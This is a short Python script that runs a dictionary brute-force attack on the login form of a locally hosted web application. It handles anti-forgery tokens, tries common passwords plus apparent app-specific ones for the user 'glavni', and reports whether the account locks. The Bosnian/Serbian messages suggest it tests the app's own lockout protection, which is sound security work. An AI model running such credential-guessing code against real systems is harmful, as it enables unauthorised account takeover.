import re
import requests
import urllib3
from time import sleep

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BASE = "https://localhost:5001"
LOGIN_GET = f"{BASE}/Auth/Login"
LOGIN_POST = f"{BASE}/Auth/Login"

WORDLIST = [
    "123456", "password", "12345678", "qwerty", "12345",
    "123456789", "letmein", "1234567", "football", "iloveyou",
    "admin", "welcome", "monkey", "login", "abc123",
    "Glavni123!", "Inspektor123!", "Sudija123!",
]

def extract_token(html: str) -> str:
    match = re.search(r'name="__RequestVerificationToken"[^>]*value="([^"]+)"', html)
    return match.group(1) if match else ""

def get_login_token(session: requests.Session) -> str:
    r = session.get(LOGIN_GET, verify=False, timeout=10)
    return extract_token(r.text)

def test_brute(username: str):
    print(f"\n=== Brute force / Dictionary attack: {username} ===")
    session = requests.Session()
    session.verify = False

    for i, pwd in enumerate(WORDLIST, start=1):
        token = get_login_token(session)
        data = {
            "username": username,
            "password": pwd,
            "__RequestVerificationToken": token,
        }

        r = session.post(LOGIN_POST, data=data, verify=False, allow_redirects=False, timeout=10)
        text_lower = r.text.lower()
        location = r.headers.get("Location", "")

        if r.status_code in (302, 303) and "Dashboard" in location:
            print(f"  [!] LOZINKA PRONADJENA / LOGIN USPJESAN: {pwd}")
            return True

        if r.status_code == 403 or "zaključan" in text_lower or "zakljucan" in text_lower or "lockout" in text_lower:
            print(f"  [OK] NALOG ZAKLJUCAN nakon {i} pokusaja - brute force zastita aktivna")
            return False

        print(f"  [-] {i}. {pwd} -> Status {r.status_code}")
        sleep(0.3)

    print("  [i] Rjecnik iscrpljen. Ako nije bilo login uspjeha, napad nije prosao.")
    return False

if __name__ == "__main__":
    test_brute("glavni")
